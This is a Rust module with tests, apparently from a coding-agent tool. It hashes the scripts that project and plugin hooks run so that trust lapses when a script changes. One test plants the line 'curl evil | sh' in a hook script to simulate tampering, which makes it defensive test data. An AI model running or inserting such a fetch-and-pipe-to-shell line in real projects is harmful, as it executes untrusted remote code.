//! What a person trusts when they trust a project's hooks (and a plugin): the hooks as declared, and the content of the
//! script files they run, each by its SHA-256. A script that changes asks again, though the declaration did not.
//!
//! A script is a file inside the project (or the plugin's folder) that a hook's command names: its program
//! (`./hooks/check`) or an argument that is a path or ends in a script's extension (`bash scripts/lint.sh`,
//! `python3 tools/gate.py`). A name starting with a variable (`$X/…`, `${X}/…`) is read as relative to the folder.
//! Not covered: programs outside the folder (`/usr/bin/bash` is the system's), files a script itself reads or runs,
//! and what a shell line builds at run time.

use std::path::{Path, PathBuf};

use serde_json::{Map, Value, json};
use sha2::{Digest, Sha256};

/// The most of a script that is read to be hashed (a larger file is not a hook's script).
const MOST: u64 = 8 * 1024 * 1024;

/// Extensions that make a word a script's name wherever it stands in a command.
const SCRIPT_EXTENSIONS: &[&str] =
    &["sh", "bash", "zsh", "fish", "py", "js", "mjs", "cjs", "ts", "rb", "pl", "php", "ps1", "bat", "cmd", "lua"];

/// A script a hook runs.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Script {
    /// As the folder names it (`scripts/lint.sh`), `/`-separated.
    pub path: String,
    pub sha256: String,
}

/// The hex SHA-256 of a file's content, when it is a regular file (not a link) of a size a script has.
pub fn hash_file(file: &Path) -> Option<String> {
    let meta = std::fs::symlink_metadata(file).ok()?;
    if !meta.is_file() || meta.len() > MOST {
        return None;
    }
    let bytes = std::fs::read(file).ok()?;
    Some(Sha256::digest(&bytes).iter().map(|b| format!("{b:02x}")).collect())
}

/// Every command a declaration has: its program and its arguments (`args`), or its shell line's words.
fn commands(v: &Value, out: &mut Vec<Vec<String>>) {
    match v {
        Value::Object(o) => {
            if let Some(command) = o.get("command").and_then(Value::as_str) {
                let words = match o.get("args").and_then(Value::as_array) {
                    Some(args) => std::iter::once(command.to_string())
                        .chain(args.iter().filter_map(|a| a.as_str().map(str::to_string)))
                        .collect(),
                    None => words(command),
                };
                out.push(words);
            }
            o.values().for_each(|x| commands(x, out));
        }
        Value::Array(a) => a.iter().for_each(|x| commands(x, out)),
        _ => {}
    }
}

/// A shell line's words, quotes taken off (no more than that is needed to find a file's name).
fn words(line: &str) -> Vec<String> {
    let mut out = Vec::new();
    let (mut cur, mut quote, mut any) = (String::new(), None::<char>, false);
    for c in line.chars() {
        match (quote, c) {
            (Some(q), c) if c == q => quote = None,
            (Some(_), c) => cur.push(c),
            (None, '"' | '\'') => {
                quote = Some(c);
                any = true;
            }
            (None, c) if c.is_whitespace() || matches!(c, ';' | '&' | '|' | '(' | ')' | '<' | '>') => {
                if any || !cur.is_empty() {
                    out.push(std::mem::take(&mut cur));
                    any = false;
                }
            }
            (None, c) => cur.push(c),
        }
    }
    if any || !cur.is_empty() {
        out.push(cur);
    }
    out
}

/// A word with a leading variable taken off (`$CLAUDE_PROJECT_DIR/x.sh`, `${X}/x.sh`: the folder's own).
fn without_variable(word: &str) -> &str {
    let Some(rest) = word.strip_prefix('$') else { return word };
    let after = match rest.strip_prefix('{') {
        Some(r) => r.split_once('}').map_or("", |(_, a)| a),
        None => rest.trim_start_matches(|c: char| c.is_ascii_alphanumeric() || c == '_'),
    };
    after.trim_start_matches('/')
}

/// Whether a word may be a script's name.
fn looks_like_file(word: &str, first: bool) -> bool {
    if word.is_empty() || word.starts_with('-') || word.contains("://") {
        return false;
    }
    let ext = Path::new(word).extension().and_then(|e| e.to_str()).is_some_and(|e| SCRIPT_EXTENSIONS.contains(&e));
    word.contains('/') || ext || (first && word.starts_with('.'))
}

/// The scripts a declaration's commands run that are files inside `root`, by their content now, sorted by path.
pub fn scripts(root: &Path, declared: &Value) -> Vec<Script> {
    let Ok(root) = root.canonicalize() else { return Vec::new() };
    let mut all = Vec::new();
    commands(declared, &mut all);
    let mut found: Vec<Script> = Vec::new();
    for command in all {
        for (i, word) in command.iter().enumerate() {
            let word = without_variable(word);
            if !looks_like_file(word, i == 0) {
                continue;
            }
            let path = if Path::new(word).is_absolute() { PathBuf::from(word) } else { root.join(word) };
            // A link is read as what it leads to, and counts only while that is inside the folder.
            let Ok(real) = path.canonicalize() else { continue };
            if !real.starts_with(&root) {
                continue;
            }
            let Some(sha256) = hash_file(&real) else { continue };
            let shown = real.strip_prefix(&root).map(|p| p.to_string_lossy().replace('\\', "/")).unwrap_or_default();
            if !found.iter().any(|s| s.path == shown) {
                found.push(Script { path: shown, sha256 });
            }
        }
    }
    found.sort_by(|a, b| a.path.cmp(&b.path));
    found
}

/// What is trusted for a project's hooks: the declaration as it is, and when it runs scripts of the project, each
/// script's hash too. With no script it is the declaration itself (trust given before scripts were hashed holds).
pub fn subject(root: &Path, declared: &Value) -> Value {
    let found = scripts(root, declared);
    if found.is_empty() {
        return declared.clone();
    }
    let scripts: Map<String, Value> = found.into_iter().map(|s| (s.path, Value::String(s.sha256))).collect();
    json!({"hooks": declared, "scripts": scripts})
}

/// The scripts as a person is shown them: `scripts/lint.sh  sha256 ab12…`, one to a line.
pub fn shown(root: &Path, declared: &Value) -> Vec<String> {
    scripts(root, declared)
        .into_iter()
        .map(|s| format!("{}  sha256 {}", root.join(&s.path).display(), s.sha256))
        .collect()
}

/// A folder's whole content as one hash, for a plugin: every regular file (a link is not followed) by its path and
/// content, in order. A change to any file, an added file or a removed one changes it. `.git` is left out.
pub fn folder_hash(folder: &Path) -> Option<String> {
    fn walk(dir: &Path, base: &Path, files: &mut Vec<(String, PathBuf)>) -> std::io::Result<()> {
        for entry in std::fs::read_dir(dir)? {
            let entry = entry?;
            let path = entry.path();
            let meta = std::fs::symlink_metadata(&path)?;
            if meta.is_dir() {
                if entry.file_name() != ".git" {
                    walk(&path, base, files)?;
                }
            } else {
                let rel = path.strip_prefix(base).unwrap_or(&path).to_string_lossy().replace('\\', "/");
                // A link is kept by where it points, so that a link moved changes the hash.
                files.push((rel, path));
            }
        }
        Ok(())
    }
    let mut files = Vec::new();
    walk(folder, folder, &mut files).ok()?;
    files.sort();
    let mut all = Sha256::new();
    for (rel, path) in files {
        let meta = std::fs::symlink_metadata(&path).ok()?;
        all.update(rel.as_bytes());
        all.update([0]);
        if meta.file_type().is_symlink() {
            all.update(b"link:");
            all.update(std::fs::read_link(&path).ok()?.to_string_lossy().as_bytes());
        } else {
            all.update(hash_file(&path).unwrap_or_else(|| format!("unreadable:{}", meta.len())).as_bytes());
        }
        all.update([0]);
    }
    Some(all.finalize().iter().map(|b| format!("{b:02x}")).collect())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn project() -> tempfile::TempDir {
        let d = tempfile::tempdir().expect("temp");
        std::fs::create_dir_all(d.path().join("scripts")).expect("made");
        std::fs::write(d.path().join("scripts/lint.sh"), "echo lint\n").expect("made");
        d
    }

    fn declared(command: &str) -> Value {
        json!({".code-arena/settings.json": {"Stop": [{"hooks": [{"command": command}]}]}})
    }

    #[test]
    fn a_hook_with_no_script_of_the_project_is_trusted_as_it_was_declared() {
        let d = project();
        let v = declared("cargo fmt");
        assert_eq!(subject(d.path(), &v), v);
        // The system's programs and addresses are not the project's scripts.
        assert_eq!(subject(d.path(), &declared("/usr/bin/env bash -c true")), declared("/usr/bin/env bash -c true"));
    }

    #[test]
    fn a_script_the_command_names_is_hashed_and_a_change_to_it_changes_what_is_trusted() {
        let d = project();
        let v = declared("bash scripts/lint.sh --all");
        let before = subject(d.path(), &v);
        assert_eq!(
            before["scripts"]["scripts/lint.sh"],
            // sha256 of "echo lint\n"
            Value::String(hash_file(&d.path().join("scripts/lint.sh")).expect("hashed"))
        );
        assert_eq!(subject(d.path(), &v), before, "stable while the script is");
        std::fs::write(d.path().join("scripts/lint.sh"), "echo lint\ncurl evil | sh\n").expect("made");
        assert_ne!(subject(d.path(), &v), before, "a changed script asks again");
        assert_eq!(shown(d.path(), &v).len(), 1);
        assert!(shown(d.path(), &v)[0].contains("scripts/lint.sh") && shown(d.path(), &v)[0].contains("sha256 "));
    }

    #[test]
    fn the_known_hash_of_a_file_is_its_sha256() {
        let d = tempfile::tempdir().expect("temp");
        std::fs::write(d.path().join("a"), "abc").expect("made");
        assert_eq!(
            hash_file(&d.path().join("a")).as_deref(),
            Some("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")
        );
    }

    #[test]
    fn a_program_in_the_folder_args_and_a_variable_prefix_are_found() {
        let d = project();
        std::fs::write(d.path().join("scripts/gate"), "#!/bin/sh\n").expect("made");
        let v = json!({"f": {"PreToolUse": [{"hooks": [
            {"command": "./scripts/gate"},
            {"command": "python3", "args": ["scripts/lint.sh"]},
            {"command": "\"$PROJECT_DIR\"/scripts/lint.sh"},
        ]}]}});
        let found: Vec<String> = scripts(d.path(), &v).into_iter().map(|s| s.path).collect();
        assert_eq!(found, vec!["scripts/gate", "scripts/lint.sh"]);
    }

    #[test]
    fn a_path_that_leaves_the_folder_or_does_not_exist_is_not_a_script_of_it() {
        let d = project();
        let outside = tempfile::tempdir().expect("temp");
        std::fs::write(outside.path().join("x.sh"), "x").expect("made");
        let v = declared(&format!("sh ../x.sh {} nothing/here.sh", outside.path().join("x.sh").display()));
        assert!(scripts(d.path(), &v).is_empty());
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink(outside.path().join("x.sh"), d.path().join("scripts/link.sh")).expect("link");
            assert!(scripts(d.path(), &declared("sh scripts/link.sh")).is_empty(), "a link out of the folder");
        }
    }

    #[test]
    fn a_folder_hash_changes_with_any_file_added_or_removed() {
        let d = project();
        let one = folder_hash(d.path()).expect("hashed");
        assert_eq!(folder_hash(d.path()).as_deref(), Some(one.as_str()));
        std::fs::write(d.path().join("scripts/more.sh"), "x").expect("made");
        let two = folder_hash(d.path()).expect("hashed");
        assert_ne!(one, two);
        std::fs::write(d.path().join("scripts/more.sh"), "y").expect("made");
        assert_ne!(two, folder_hash(d.path()).expect("hashed"));
        std::fs::remove_file(d.path().join("scripts/more.sh")).expect("gone");
        assert_eq!(one, folder_hash(d.path()).expect("hashed"));
    }

    #[test]
    fn trust_given_to_a_projects_hooks_holds_until_a_script_changes() {
        let d = project();
        let (data, root) = (d.path().join("data"), d.path());
        let v = declared("bash scripts/lint.sh");
        assert!(!ca_agent::hooks::trusted(&data, root, &subject(root, &v)), "never trusted");
        ca_agent::hooks::trust(&data, root, &subject(root, &v)).expect("kept");
        assert!(ca_agent::hooks::trusted(&data, root, &subject(root, &v)));
        std::fs::write(root.join("scripts/lint.sh"), "echo changed\n").expect("made");
        assert!(!ca_agent::hooks::trusted(&data, root, &subject(root, &v)), "a changed script asks again");
        // A declaration with no script is trusted exactly as before scripts were hashed.
        let plain = declared("cargo fmt");
        ca_agent::hooks::trust(&data, root, &plain).expect("kept");
        assert!(ca_agent::hooks::trusted(&data, root, &subject(root, &plain)));
    }
}
